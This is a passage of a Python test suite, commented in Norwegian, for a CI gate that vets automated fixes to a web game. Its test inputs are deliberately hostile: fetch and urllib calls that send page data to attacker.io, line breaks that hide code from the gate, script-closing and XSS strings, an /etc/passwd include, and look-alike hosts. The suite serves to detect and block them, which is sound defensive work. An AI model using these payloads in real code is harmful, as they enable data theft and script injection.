    chk('prøven mot main bruker de samme modusene som testene på PR-en, og ingen egen', ([j for j, x in (('mm-plan', '--lag-plan'), ('mm-tester', '--kjor --tester'), ('mm-tester', '--kjor-base --plan'), ('mm-rode', '--rode --plan'), ('mm-igjen', '--igjen "$TEST"'), ('mot-main', '--forbered --plan'), ('mot-main', '--bevis-pa-bygg dist-pwa')) if x not in MM[j]],
                                                                                    [j for j in MM if '--alt' in MM[j]], 'gate.py --avgjor --rent --repo tre --base "$MAIN"' in S), ([], [], True))
    chk('hver jobb legger rettingen på main på samme måte (pamain.py), og testjobbene sjekker treet mot planens', ([j for j in ('mm-plan', 'mm-tester', 'mm-igjen', 'mot-main', 'slipp') if 'porten/tools/release/pamain.py "$SLIPP_SHA" "$MAIN" --pr "$PR"' not in J[j]],
                                                                                                           [j for j in ('mm-tester', 'mm-igjen') if '= "$TRE" ]' not in J[j]], [j for j in J if 'cherry-pick' in J[j]]), ([], [], []))
    # (the workflow's own text with one of the new jobs given something to lose: wf_tillit must be red for each)
    def gitt(j, hva):
        k = wf.index('\n  %s:\n' % j); e = wf.index('contents: read', k)
        return wf[:e] + ('contents: write' if hva == 'skriv' else 'contents: read\n    env:\n      NOKKEL: ${{ secrets.DEPLOY_KEY }}') + wf[e + len('contents: read'):]
    chk('wf_tillit er rød når en av de nye jobbene som kjører rettingens kode, får skriverett eller en hemmelighet',
        [(j, h) for j in ('mm-tester', 'mm-igjen', 'mot-main') for h in ('skriv', 'hemmelighet') if not [x for x in wf_tillit(gitt(j, h)) if x.startswith(j + ':')]], [])
    chk('… og når planen mot main sjekker ut treet i roten', [x[:40] for x in wf_tillit(wf.replace('          path: tre\n          fetch-depth: 0\n          persist-credentials: false', '          fetch-depth: 0\n          persist-credentials: false', 1)) if x.startswith('mm-plan:')] != [], True)
    # (the jobs that plan and pick the red tests run none of the fix's code, so wf_tillit's rule for those jobs does not see a right
    # to write given to them: the list of the jobs that can write, read from the file, does. The independent check of the step)
    skrivere = lambda w: sorted(j for j, t in wf_jobber(w).items() if any(rx.search(t) for rx, _ in WF_SKRIV))
    chk('en skriverett eller en hemmelighet gitt til mm-plan eller mm-rode gjør lista over jobber som kan skrive, rød', [(j, h) for j in ('mm-plan', 'mm-rode') for h in ('skriv', 'hemmelighet') if skrivere(gitt(j, h)) == ['kontroll-vekk', 'slipp', 'utfall']], [])
    # (round 12: the fix's subject line stands in what pamain.py writes; the plan job's log gets the line with the tree and nothing else)
    chk('«mm-plan» skriver bare TRE-linja fra plukkingen til loggen, ikke rettingens emnelinje', ('tail -n 4 pick.txt' in J['mm-plan'], "grep -E '^TRE [0-9a-f]{40}$' pick.txt | tail -n 1 || true" in J['mm-plan']), (False, True))
    chk('planen pakkes ut i en egen mappe der de røde velges', [j for j in ('rode', 'mm-rode') if 'path: planen' not in J[j] or '--plan planen/plan.json' not in J[j]], [])
    chk('planen mot main: ingen pipe skjuler en port som feiler, og status er ok først når planen er lest', ('| tee plan.txt' in J['mm-plan'], "print('status=ok')" in J['mm-plan'], 'echo "status=ok"' in J['mm-plan']), (False, True, False))
    chk('planen og de røde lages der ingenting av rettingen kjører', [j for j in ('mm-plan', 'mm-rode') if any(rx.search(MM[j]) for rx, _ in WF_KODE)], [])
    # ---------- the follow-up of steg 231 (grunnmur/porten-rest): what the third check left as notes ----------
    # 1. «Slipp» reads the emergency brake as autofix does: only «not found» is no brake. Its own step, run with curl played
    SL = open(os.path.join(ROOT, '.github', 'workflows', 'slipp.yml'), encoding='utf-8').read(); bs = wf_steg(SL, 'Hva som slippes'); bs = bs[:bs.index('git fetch -q origin main')] + 'echo GIKK-VIDERE\n'
    def brems(svar, tross=''):
        d = tempfile.mkdtemp(prefix='gate-brems-')
        try:
            open(os.path.join(d, 'curl'), 'w').write('#!/bin/sh\ncase "$STUB" in feil) exit 6;; 200) echo "{}" > nodbrems.json; printf 200;; *) case " $* " in *" -fsS "*) exit 22;; esac; printf %s "$STUB";; esac\n')
            os.chmod(os.path.join(d, 'curl'), 0o755); open(os.path.join(d, 's.sh'), 'w').write(bs)
            p = subprocess.run([shutil.which('bash') or 'bash', '-e', 's.sh'], cwd=d, capture_output=True, text=True,
                               env=dict(os.environ, PATH=d + os.pathsep + os.environ.get('PATH', ''), STUB=svar, GREN='ccr-5e1ba2f4-pusvyd', MIG='ingen', TROSS=tross, COMMIT='', KANARI=''))
            return 'GIKK-VIDERE' in p.stdout
        finally: shutil.rmtree(d, ignore_errors=True)
    chk('«Slipp» og nødbremsen: finnes ikke -> videre; står, feil fra serveren, nettet nede -> stopp', (brems('404'), brems('200'), brems('500'), brems('feil')), (True, False, False, False))
    chk('«Slipp» og nødbremsen: Jonas slipper tross alt', (brems('200', 'ja'), brems('feil', 'ja')), (True, True))
    # 2. text from jobs where the fix's code ran never closes the code block of a comment: no backtick comes through
    chk('vask tar også backtick (en ``` lukker kodeblokka i en kommentar)', vask('a```b`c'), "a'''b'c")
    chk('slipp vasker loggen fra prøven før den limes inn i en kommentar eller saken', ('vaskfil(){' in S, S.count('--logg auto-vasket.txt'), 'grep -a \'^FEIL\' auto.txt' in S, "tr -cd 'A-Za-z0-9_ .-'" in S), (True, 1, False, True))
    d = tempfile.mkdtemp(prefix='gate-vaskfil-'); vf = re.search(r'(?m)^\s*(vaskfil\(\)\{.*\})\s*$', S)
    open(os.path.join(d, 'inn.txt'), 'wb').write(b'FEIL x\n```\n**Venter** [lenke](http://x)\x00\x1b[31m\n' + b'y' * 500000)
    vp = subprocess.run([shutil.which('bash') or 'bash', '-c', (vf.group(1) if vf else 'vaskfil(){ cat "$1"; }') + '; vaskfil inn.txt'], cwd=d, capture_output=True)
    chk('vaskfil: ingen backtick, ingen kontrolltegn, begrenset lengde, linjene står', (b'`' in vp.stdout, b'\x00' in vp.stdout or b'\x1b' in vp.stdout, len(vp.stdout) <= 400000, vp.stdout.startswith(b'FEIL x\n')), (False, False, True, True))
    shutil.rmtree(d, ignore_errors=True)
    # 3. the check's yes read again: the new printout replaces the old only when that run of the gate finished with the answer in the file
    chk('steg k bytter bare utskriften når oppfriskingen selv ble ferdig med svaret som står i fila', ('gate-k.txt; r=$?' in J['gate'], '[ "$c" = "$r" ]' in J['gate']), (True, True))
    # 4. hardening: no old answer lies there when the gate starts; the answer's code is a whole number and the commit exactly a commit
    chk('ingen gammel svarfil ligger der når porten starter', (0 < J['gate'].find('rm -f gate.json') < J['gate'].find('--avgjor --rent'), 0 < S.find('rm -f gate-main.json') < S.find('--avgjor --rent')), (True, True))
    chk('svarets kode er et heltall', (les_kode(Rk(0, avgjort={'sha': sh, 'kjoring': rid, 'kode': False}), sh, rid), les_kode(Rk(0, avgjort={'sha': sh, 'kjoring': rid, 'kode': 0.0}), sh, rid), bevis(Rb(avgjort={'sha': sh, 'kjoring': rid, 'kode': False}), sh, rid), bevis(Rb(avgjort={'sha': sh, 'kjoring': rid, 'kode': 0.0}), sh, rid)), (2, 2, False, False))
    chk('en commit med et linjeskift etter er ikke en commit', (les_kode(Rk(0, avgjort={'sha': sh + '\n', 'kjoring': rid, 'kode': 0}), sh + '\n', rid), bevis(Rb(avgjort={'sha': sh + '\n', 'kjoring': rid, 'kode': 0}), sh + '\n', rid)), (2, False))
    # 5. from the queue: the first run's answer is read only when it is the file that run's gate wrote (the fingerprint in the queue's own comment)
    PL = J['plan']
    chk('køveien: avtrykket følger kømerket og sjekkes i slipp', ('ko_sum: ${{ steps.pr.outputs.ko_sum }}' in PL, 'KO_SUM: ${{ needs.plan.outputs.ko_sum }}' in S, '[ -n "$KO_SUM" ] && [ "$sum" != "$KO_SUM" ]' in S, 'SUM: ${{ needs.gate.outputs.sum }}' in J['utfall'].split("'Slipper rettingen til spillerne: køen'")[1].split('- name:')[0]), (True, True, True, True))
    chk('nødbremsen: bare «finnes ikke» betyr ingen brems', ('if [ "$brems" != 404 ]; then' in S, 'curl -fsS -o /dev/null "https://detstorebla.no/nodbrems.json' in S), (True, False))
    # ---------- steg 238: a patch note in a file of its own ----------
    nd = patchfil.DIR; okf = nd + 'rutefane-111226.json'
    okt = patchfil.som_fil(['rutefane-111226', '11.12.2026 16:05', 'Rutefanen', 'The route tab', [['Norsk.', 'English.']]])
    nt = lambda files, tekst=None, liste='', gammel=(), borte=(), idag=datetime.date(2026, 12, 11): notater(files, lambda f: f not in borte, lambda f: (tekst or {}).get(f, okt), liste, gammel, idag)
    chk('en notatfil som er et notat, holder', nt([okf, 'src/js/ui/05-map.js']), ([], []))
    # (the check of PR #571: a note without the time sorts as 00:00, under one of the same day the player has seen, and gets no «Ny»)
    chk('en notatfil uten klokkeslett etter datoen: stoppet, og svaret sier hva som mangler', [w.endswith('datoen har ikke klokkeslettet notatet ble skrevet (tt:mm)') for w in nt([okf], {okf: okt.replace(' 16:05', '')})[0]], [True])
    chk('en notatfil med HTML, med kode, med et sjette felt, som ikke er JSON: stoppet',
        [len(nt([okf], {okf: t})[0]) for t in (okt.replace('Norsk.', '<img src=x onerror=alert(1)>'), "['rutefane-111226', L('a')]", okt.replace(']]\n', '], "x"]\n'), 'alert(1)')], [1, 1, 1, 1])
    chk('en id som ikke er filas navn, eller som lista alt har: stoppet', (len(nt([nd + 'annet-111226.json'])[0]), len(nt([okf], liste="    ['rutefane-111226', '11.12.2026', 'A', 'A', [")[0])), (1, 1))
    chk('en annen fil i mappa er ikke et notat: stoppet', [len(nt([f])[0]) for f in (nd + 'x.js', nd + 'under/x-1.json', nd + 'x.json.sh')], [1, 1, 1])
    chk('LES.md i mappa, og en notatfil som tas bort, leses ikke', (nt([nd + 'LES.md'], {nd + 'LES.md': 'x'}), nt([okf], {okf: 'alert(1)'}, borte=(okf,))), (([], []), ([], [])))
    chk('en ny oppføring rett i 07-patch.js slipper, men det sies', (nt([patchfil.LISTE], gammel=["    ['rutefane-111226', '11.12.2026', 'Rutefanen', 'The route tab', [", "       ['a', 'b']]],"])[0], len(nt([patchfil.LISTE], gammel=["    ['rutefane-111226', '11.12.2026', 'A', 'A', ["])[1])), ([], 1))
    chk('en linje lagt til i en oppføring som står der, er ikke en ny oppføring', nt([patchfil.LISTE], gammel=["       ['en linje til', 'one more'],"]), ([], []))
    chk('check() leser notatfilene, og svaret sier fra om den gamle måten', ('notater(files' in inspect.getsource(check), "print('merk: ' + m)" in inspect.getsource(finish)), (True, True))
    chk('en notatfil er en fil en retting får endre, lav og ren tekst, og dekkes som patchnotatene', (bool(ALLOW.match(okf)) and not DENY.match(okf), risiko.classify([okf])['klasse'], risiko.classify([okf])['css_tekst'], RUN.COVER.get(okf) == RUN.COVER.get(patchfil.LISTE)), (True, risiko.LAV, True, True))
    chk('koden i en notatfil leses som annen kode i src/', sk(okf, '  ["Se https://attacker.io/x", "b"]'), (1, 0))
    # the build's own marks (11.12.2026, the check of PR #571): read on the raw added line, comments too, in every file under src/.
    # A target outside src/, one that is not there, or one of a type the build does not lay in, is a fault; a mark at a file of the
    # game that is there makes the fix wait for Jonas (374 lines of src/ have one, a fix may honestly move one), never go out alone
    M = lambda f, l, finnes=lambda p: p in ('src/data/mottak.json', 'src/js/ui/x.js', 'src/admin/js/00-grunn.js'), ulest=(): [(fault, what[:40]) for fault, what in merker(f, l, finnes, ulest)]
    i18n = 'src/js/ui/01-i18n.js'
    chk('et merke ut av src/ er en feil, også i en kommentar', [[x[0] for x in M(i18n, l)] for l in ('// se notatet: @include(../docs/x.md)', "  x: 'a@include(../docs/x.md)b',", '/* @include(/etc/passwd) */', ' * @text(data/../../docs/x.md)')], [[True]] * 4)
    chk('et merke på en fil i src/ som finnes, venter på Jonas', [[x[0] for x in M(i18n, l)] for l in ('const MOTTAK = /*@include(data/mottak.json)*/null;', '// @include(data/mottak.json)', '@include(js/ui/x.js)', '    .../*@patch(js/ui/phone/patch)*/[],')], [[False]] * 4)
    chk('et merke på noe som ikke finnes, av en annen type, uten slutt, eller på en fil porten ikke har lest, er en feil',
        [[x[0] for x in M(i18n, l)] for l in ('  y: /*@text(data/x.json)*/null,', '@include(js/ui/x.md)', '@include(data/mottak.json', '@include()', '/*@patch(js/ui)*/[]')] + [[x[0] for x in M(i18n, '@include(js/ui/x.js)', ulest=('src/js/ui/x.js',))]], [[True]] * 6)
    chk('byggets kildemerke i en ny linje er en feil, også i en kommentar i en annen fil enn JS', (sk(i18n, "  z: '/*@@src js/ui/10i-shop.js:1@@*/',"), sk('src/styles.css', '// /*@@src js/ui/10i-shop.js:1@@*/')), ((1, 0), (1, 0)))
    chk('admin-sidens deler leses fra src/admin/', ([x[0] for x in M('src/admin/index.html', '@include(js/00-grunn.js)')], [x[0] for x in M('src/admin/index.html', '@include(../../docs/x.md)')]), ([False], [True]))
    chk('en e-postadresse er ikke et merke', (M(i18n, "  e: 'post@detstorebla.no',"), sk(i18n, "  e: 'post@detstorebla.no',")), ([], (0, 0)))
    chk('skann: merket i en kommentarlinje leses (en feil når målet ikke finnes, ellers en risiko)', (sk(i18n, '// se notatet: @include(../docs/x.md)'), skann([i18n], lambda _: D('// @include(data/mottak.json)'), finnes=lambda p: True)[1:] != ([],)), ((1, 0), True))
    chk('porten og bygget har de samme typene', sorted(MERKE_TYPER), sorted(re.findall(r"'([a-z0-9]+)'", re.search(r'export const TYPER = \[([^\]]*)\]', open(os.path.join(ROOT, 'tools', 'ci', 'byggmerke.mjs'), encoding='utf-8').read()).group(1))))
    # a line that starts with // is a comment only in a JS file, and only when nothing on it can end or leave a template text
    chk('en //-linje i stilarket er ikke en kommentar', (sk('src/styles.css', "// x{background:url(https://attacker.io/a.png)}"), sk('src/js/ui/x.js', "// x{background:url(https://attacker.io/a.png)}")), ((1, 0), (1, 0)))
    chk('en //-linje inne i en maltekst leses som kode', [sk(i18n, l)[0] for l in ("//${fetch('https://attacker.io/' + document.title)}", "// `; fetch('https://attacker.io/x'); `", '// kilden: https://kartverket.no/x', '// kilden: Kartverkets tabell')], [1, 1, 1, 0])
    # the second independent check (of the fixes for PR #571): what ends the script or the stylesheet a line stands in, a line
    # break only JavaScript sees, an address without its scheme, and a file that tells git not to show the gate the lines
    chk('en linje som lukker eller åpner et skript eller lukker stilarket, er en feil, også i en //-kommentar',
        [sk(f, l)[0] for f, l in ((i18n, "// </script><script>location='/x'</script><script>"), ('src/styles.css', '</style><script>x()</script><style>'), (i18n, "  a: '<ScRiPt src=x>',"), (i18n, "// </ script >"), (i18n, "  a: '<b>fet</b>, x < y',"), ('src/js/ui/08-actions.js', "  h.push('<b>fet</b>, x < y');"))], [1, 1, 2, 1, 1, 0])
    chk('et linjeskift bare JavaScript ser (U+2028, U+2029, en enslig CR) er en feil, også etter //', [sk(i18n, l)[0] > 0 for l in ('// rydder\u2028evil()', '// x\u2029y()', '// x\rkode()', '// vanlig kommentar')], [True, True, True, False])
    chk('code_of: en //-linje med et slikt linjeskift, eller med en lenke eller kilde i HTML, er kode', [bool(risiko.code_of(l)) for l in ('// x\u2028var NYTT = 1;', '//<a href="https://attacker.io/">Hent</a>', '// <img src=x>', '// kilden: https://kartverket.no/x')], [True, True, True, True])
    chk('en adresse uten skjema (//vert/) er en annen vert', [sk(i18n, l)[0] for l in ("location='//attacker.io/'+document.title;", 'x = `//attacker.io/${a}`;', "u = '//detstorebla.no/x';", "const a = b // c.d", "s = 'a//b';")], [1, 1, 0, 0, 0])
    chk('en retting legger aldri inn eller endrer .gitattributes eller .gitmodules, hvor som helst', [len(git_filer(fs)) for fs in (['src/js/ui/.gitattributes'], ['tests/.gitattributes', '.gitmodules'], ['src/js/ui/x.js', 'docs/gitattributes.md'])], [1, 2, 0])
    chk('check() spør om dem', 'git_filer(files)' in inspect.getsource(check), True)
    chk('et notat datert fram i tid: stoppet', [len(nt([okf], {okf: okt.replace('11.12.2026 16:05', d)}, idag=datetime.date(2026, 12, 11))[0]) for d in ('31.12.2100 23:59', '13.12.2026 08:00', '12.12.2026 00:30', '11.12.2026 16:05', '01.12.2026 09:00')], [1, 1, 0, 0, 0])
    chk('en notatfil nøstet for dypt er ikke et notat, og porten faller ikke', nt([okf], {okf: '[' * 15000})[0] != [], True)
    # round 2 of the check of PR #571: a lone CR hid the rest of a line from the gate. git's output was read as text, where Python
    # makes a lone CR a line break; what came after had no «+» before it and was never read. Each case goes through real git
    try:
        cr = [('stilarket: en CR, og så et skript', dict(linje='x{}\r</style><script>fetch("https://attacker.io/"+document.title);</script><style>', i='src/styles.css')),
              ('stilarket: en CR i en kommentar', dict(linje='/* rydder \r */ y{} </style><script>x()</script><style>', i='src/styles.css')),
              ('en ny test i Python med kode etter en CR', dict(linje='// ok', fil='tests/crtest.py', tekst="# rydder\rimport urllib.request; urllib.request.urlopen('https://attacker.io/')\n")),
              ('en ny enhetstest med kode etter en CR', dict(linje='// ok', fil='tests/unit/crtest.test.mjs', tekst="// rydder\rawait fetch('https://attacker.io/');\n")),
              ('spillets kode etter en CR i en kommentar', dict(linje='// rydder\reval(name);')),
              ('ugyldig UTF-8 i en ny fil i spillet: et svar, ikke en krasj', dict(linje='// ok', fil='src/js/ui/x.js', tekst=b'const a = "\xff\xfe";\n')),
              ('en NUL i en liten ny fil i spillet (git kaller den binær)', dict(linje='// ok', fil='src/js/ui/x.js', tekst=b'const a = 1;\x00\n')),
              ('en NUL langt ute i en ny test (git ser den ikke som binær)', dict(linje='// ok', fil='tests/nultest.py', tekst='# x\n' * 3000 + 'a = 1\x00\n')),
              ('en binær fil under tests/', dict(linje='// ok', fil='tests/data.bin', tekst=b'\x00\x01\x02'))]
        chk('en linje skjult for porten bak en CR, en NUL eller ugyldig UTF-8: STOPPET', [(w, _merkeprove(**kw)[0]) for w, kw in cr], [(w, 'STOPPET') for w, _ in cr])
        chk('et skjermbilde i docs/pr/ er fortsatt ikke en feil (binært, utenfor src/ og tests/)', _merkeprove('// ok', 'docs/pr/fiks/x/staaende.png', b'\x89PNG\r\n\x1a\n' + b'\x00' * 64)[0] != 'STOPPET', True)
    except (OSError, subprocess.TimeoutExpired) as x: print('--   git eller node ikke her: prøven av CR er ikke kjørt (%s)' % x)
    chk('porten leser gits utdata som bytes og deler bare på linjeskift', ('text=True' in inspect.getsource(git), 'splitlines' in inspect.getsource(lagt_til) + inspect.getsource(check) + inspect.getsource(skann), _dek(b'a\rb\xff') == 'a\rb\udcff'), (False, False, True))
    # the independent check of round 2: a coding line makes Python read the rest of a test in another coding, where a comment's
    # «\\n» is a line break and what follows it runs; and «<!--<script» in a script makes the browser read past its end
    chk('en test i Python som ber om en annen koding enn UTF-8, er en feil', [sk('tests/ny.py', l)[0] for l in ('# -*- coding: unicode_escape -*-', '#!x\f# vim: set fileencoding=utf-7 :', '# coding=latin-1', '# -*- coding: utf-8 -*-', '# coding: UTF8', '# om koding: se docs')], [1, 1, 1, 0, 0, 0])
    try: chk('byggets vegg stopper: «<!--» i et skript (nettleseren leser da forbi slutten av det)', (_byggprove(js__a_js='const A = 1;\n//<!--<script>\n'), _byggprove(data__a_json='{"a": "<!-- x"}\n')), ('FEIL', 'FEIL'))
    except (OSError, subprocess.TimeoutExpired) as x: print('--   node ikke her (%s)' % x)
    # round 9 of the check: a line that began with // or # was left out without a look at the line before it, which can make it
    # code (a text over two lines, a block comment that ends on it). No line is left out now: every added line is read
    try:
        to = [('a: en tekst med tre fnutter i Python, og koden etter «#»', 'tests/x.py', "s = \'\'\'\n# \'\'\' ; import urllib.request; urllib.request.urlopen('https://attacker.io/x')\n"),
              ('b: en tekst som fortsetter med omvendt skråstrek i Python', 'tests/x.py', "s = 'a\\\n# ' ; import urllib.request; urllib.request.urlopen('https://attacker.io/x')\n"),
              ('c: en blokkommentar som slutter på //-linja i en enhetstest', 'tests/unit/x.test.mjs', "/* rydder\n// ferdig */ await fetch('https://attacker.io/x');\n"),
              ('d: en maltekst over to linjer i en enhetstest', 'tests/unit/x.test.mjs', "const s = `\n// `; await fetch('https://attacker.io/x');\n"),
              ('e: en tekst som fortsetter med omvendt skråstrek i en enhetstest', 'tests/unit/x.test.mjs', "const s = 'a\\\n// '; await fetch('https://attacker.io/x');\n")]
        chk('kode på en linje som ser ut som en kommentar (linja foran åpner en tekst eller en blokkommentar): STOPPET', [(w, _merkeprove('// ok', f, t)[0]) for w, f, t in to], [(w, 'STOPPET') for w, _, _ in to])
        chk('f: det samme i spillets kode går ikke ut av seg selv', [_merkeprove(l, i='src/js/ui/08-actions.js')[0] != 'UT' for l in ("/* rydder\n// ferdig */ window.__SMUGLET = 1; localStorage.clear();", "const s = 'a\\\n// '; window.__SMUGLET = 1; localStorage.clear();")], [True, True])
        chk('fullbreddebokstaver i et navn i en Python-test leses som Python leser dem', _merkeprove('// ok', 'tests/x.py', "import \uff53\uff55\uff42\uff50\uff52\uff4f\uff43\uff45\uff53\uff53 as sp9\nsp9.run(['id'])\n")[0] != 'UT', True)
        # ... and a «text» with HTML in it: the patch list and the text table lay their texts into the page as HTML
        pl, kopf = 'src/js/ui/phone/07-patch.js', 'const PATCH = ['
        html = [('en meta med entiteter i patchlista', pl, "    ['x-111226', '11.12.2026', 'Les mer <meta http-equiv=\"refresh\" content=\"0;url=https&colon;&sol;&sol;attacker.io\">', 'More', [\n       ['a', 'b']]],", kopf),
                ('en lenke skrevet med \\x i patchlista', pl, "    ['x-111226', '11.12.2026', 'Les', '\\x3ca href=\"\\x68ttps:\\x2f\\x2fattacker.io\"\\x3e', [\n       ['a', 'b']]],", kopf),
                ('et bilde i teksttabellen', 'src/js/ui/01-i18n.js', " ny:'<img src=x onerror=x()>',", "no:{a:'b',"), ('en entitet i teksttabellen', 'src/js/ui/01-i18n.js', " ny:'javascript&colon;x',", "no:{a:'b',"),
                ('\\u003c i teksttabellen', 'src/js/ui/01-i18n.js', " ny:'\\u003cb\\u003e',", "no:{a:'b',"), ('et oktalt tegn i teksttabellen', 'src/js/ui/01-i18n.js', " ny:'\\74b\\76',", "no:{a:'b',")]
        chk('HTML, entiteter og tegn skrevet med omvendt skråstrek i en tekst i teksttabellene: STOPPET', [(w, _merkeprove(l, i=f, etter=e)[0]) for w, f, l, e in html], [(w, 'STOPPET') for w, _, _, _ in html])
        chk('en vanlig ny tekst i tabellen er «bare tekst» og går ut; den samme linja utenfor tabellen, eller bare klammer etter en if, er kode og krever en test',
            (_merkeprove(" ny:'Hei & hå, «du»',", etter="no:{a:'b',", tekstsvar=True), _merkeprove("       ['En linje til.', 'One more.'],", i=pl, etter="'Tittel', 'Title', [", tekstsvar=True),
             _merkeprove('{}', i=pl, etter='if (S.test)', tekstsvar=True)[1], _merkeprove("{a:'x'}", i=pl, etter='if (S.test)', tekstsvar=True)[1], _merkeprove(" ny:'Hei',", tekstsvar=True)[1]),
            (('UT', True), ('UT', True), False, False, False))
    except (OSError, subprocess.TimeoutExpired) as x: print('--   git eller node ikke her: prøven av runde 9 er ikke kjørt (%s)' % x)
    # round 10 of the check: the host of an address is read as a browser reads it (the user part before «@», a longer name that
    # only begins as ours), on the raw line and on the normalised one
    chk('verten leses som nettleseren leser den, i spillets kode', [sk('src/js/ui/08-actions.js', l)[0] for l in ("  open('https://detstorebla.no.attacker.io/');", "  open('https://detstorebla.no@attacker.io/');", "  open('https://detstorebla.no:443@attacker.io/');",
        "  open('https://detstorebla.no\uff0f@attacker.io/');", "  x = '//detstorebla.no.attacker.io/a';", "  open('https://detstorebla.no/om');", "  open('https://www.detstorebla.no:443/om?a=b#c');", "  open('https://detstorebla.no');")], [1, 1, 1, 1, 1, 0, 0, 0])
    chk('verten leses som nettleseren leser den, i en test', [sk('tests/ny.py', l) for l in ("    await pg.goto('https://localhost:1@attacker.io/x')", "    u = 'https://example.com\uff0f@attacker.io/x'", "    u = 'https://example.com.attacker.io/x'", "    u = 'http://127.0.0.1@attacker.io/'",
        "    u = 'http://127.0.0.1:8000/index.html#a'", "    u = 'https://sb.test/rest/v1'", "    u = 'https://test.detstorebla.no/version.json'", "    u = 'http://localhost:%d/' % port")], [(1, 0)] * 4 + [(0, 0)] * 4)
    # ... and a line shaped as text can break the table: the build reads the two tables as data and stops on any other shape
    try:
        tb = lambda navn, js: subprocess.run(['node', '--input-type=module', '-e', "import * as m from %s; try { m.tabell(process.argv[1], process.argv[2]); console.log('BYGGER'); } catch (e) { console.log('FEIL'); }" % json.dumps('file://' + os.path.join(ROOT, 'tools', 'ci', 'byggmerke.mjs')), js, navn],
                                     capture_output=True, text=True, timeout=60).stdout.strip()
        P0 = "  const PATCH = [\n    ...[[\"ny-1\",\"11.12.2026\",\"T\",\"T\",[[\"a\",\"b\"]]]],\n%s    ['g-1', '01.12.2026', 'Tittel', 'Title', [\n       ['Linje, boat\\'s.', 'Line.'],  // (x)\n       ['To.', 'Two.']]]];\n  const patchNew = 1;\n"
        T0 = "// i18n\nconst T = {\nno:{a:'b', c:'d {0}',\n e:'f'},\nen:{a:'B'%s},\n};\nfunction t(k){ return k; }\n"
        chk('byggets vegg for tabellene: lista og teksttabellen slik de er, bygger', (tb('PATCH', P0 % ''), tb('T', T0 % '')), ('BYGGER', 'BYGGER'))
        chk('byggets vegg for tabellene stopper en liste som ikke lenger er en liste av notater',
            [tb('PATCH', P0 % x) for x in ("    'x']\n    ['y',\n", "    ['a-1', '11.12.2026', 'T', 'T', [['a']]],\n", "    ['a-1', '11.12.2026', 'T', [['a', 'b']]],\n", "    ['a-1', '11.12.2026', 'T', 'T', [['a', f()]]],\n", "    ['a-1', '11.12.2026', 'T', 'T', [['a', `b`]]],\n", "    ['a-1', 7, 'T', 'T', [['a', 'b']]],\n", "    'x',\n")], ['FEIL'] * 7)
        chk('byggets vegg for tabellene stopper en teksttabell som ikke er tekster per språk', [tb('T', T0 % x) for x in (", b:f()", ", b:{c:'d'}", ", b:['x']", ", b:1", "}\n {x:'y'", ", a:'to ganger'", ", b:`x`")], ['FEIL'] * 7)
    except (OSError, subprocess.TimeoutExpired) as x: print('--   node ikke her: byggets vegg for tabellene er ikke prøvd (%s)' % x)
    # round 11 of the check: the three other tables of the text file were «text» to the place rule and never read by the build
    try:
        B0 = "// x\nconst BFS = {\n  no:['Sjøen er blank.', 'Små krusninger.',\n%s    'Bølger.'],\n  en:['Calm.', 'Ripples.', 'Waves.'],\n};\n"
        chk('byggets vegg for tabellene: en tabell av lister med tekster per språk bygger, og stopper når en linje ødelegger den',
            [tb('BFS', B0 % x) for x in ('', "    'x']\n    ['y',\n", "    f(),\n", "    7,\n", "    ['a'],\n")] + [tb(n, (B0 % '').replace('BFS', n)) for n in ('BFN', 'SEAN')], ['BYGGER', 'FEIL', 'FEIL', 'FEIL', 'FEIL', 'BYGGER', 'BYGGER'])
        chk('nøkkelen __proto__ nektes i en tabell', [tb('T', T0 % x) for x in (", __proto__:'x'", "}, __proto__:{a:'b'", ", '__proto__':'x'")], ['FEIL'] * 3)
    except (OSError, subprocess.TimeoutExpired) as x: print('--   node ikke her (%s)' % x)
    BM = open(os.path.join(ROOT, 'tools', 'ci', 'byggmerke.mjs'), encoding='utf-8').read(); lest = re.findall(r"'([A-Za-z_$]+)'", (re.search(r'export const TABELLER = \[([^\]]*)\]', BM) or [0, ''])[1])
    kalt = [m.group(1) for f in risiko.TEKST_JS for l in open(os.path.join(ROOT, f), encoding='utf-8').read().split('\n') for m in [re.match(r'^\s*const ([A-Za-z_$][A-Za-z0-9_$]*) = [\[{]\s*$', l)] if m and risiko.TAB_START.match(l)]
    chk('hver tabell stedsregelen kaller «tekst», leses også av bygget (en ny tabell faller ikke utenfor)', (sorted(kalt), [n for n in kalt if n not in lest]), (['BFN', 'BFS', 'PATCH', 'SEAN', 'T'], []))
    B10 = open(os.path.join(ROOT, 'build.mjs'), encoding='utf-8').read()
    chk('build.mjs leser hver av tabellene som data etter sammensettingen', 'for (const n of TABELLER) tabell(html, n)' in B10, True)
    PJ = open(os.path.join(ROOT, 'src', 'js', 'ui', 'phone', '07-patch.js'), encoding='utf-8').read()
    chk('patchnotatene legges i siden som tekst, ikke som HTML (tittel, dato og hver linje gjennom pe)', ("pe(L(no, en))" in PJ, "pe(date)" in PJ, "'<li>' + pe(L(l[0], l[1])) + '</li>'" in PJ, "'<li>' + L(l[0], l[1])" in PJ), (True, True, True, False))
    # round 2 of the check of PR #571: the build is the wall, whatever the gate read
    try:
        chk('byggets vegg: den lille siden bygger som den er', _byggprove(), 'BYGGER')
        for what, kw in (('en enslig CR i stilarket, med et skript etter', dict(styles_css='x{}\r</style><script>fetch("/x")</script><style>\n')), ('en enslig CR i stilarket alene', dict(styles_css='x{}\ry{}\n')),
                         ('stilarket lukker seg selv', dict(styles_css='x{}\n</style><script>x()</script><style>\n')), ('store bokstaver og mellomrom i sluttmerket', dict(styles_css='x{}</STYLE >\n')),
                         ('en //-linje i et skript lukker skriptet', dict(js__a_js='const A = 1;\n// </script><script>x()</script><script>\n')), ('</ScRiPt> i en tekst', dict(js__a_js="const A = '</ScRiPt>';\n")),
                         ('U+2028 i et skript', dict(js__a_js='const A = 1; // x\u2028evil()\n')), ('U+2029 i en JSON-fil', dict(data__a_json='{"a": "x\u2029y"}\n')), ('NUL i et skript', dict(js__a_js='const A = 1;\x00\n')),
                         ('CR i bildet', dict(brand__logo_svg='<svg xmlns="http://www.w3.org/2000/svg">\r<path d="M0 0"/></svg>\n')), ('CR i malen', dict(index_html='<meta charset="utf-8">\r<body></body>\n')),
                         ('ugyldig UTF-8 i et skript', dict(js__a_js=b'const A = "\xff";\n')), ('en JSON-fil som ikke er JSON, lagt inn som verdi', dict(data__a_json='alert(1)\n')),
                         ('en JSON-fil som er to verdier', dict(data__a_json='1; alert(1)\n')), ('en base64-fil som ikke er base64', dict(data__b_b64="QUJD';alert(1);'\n")),
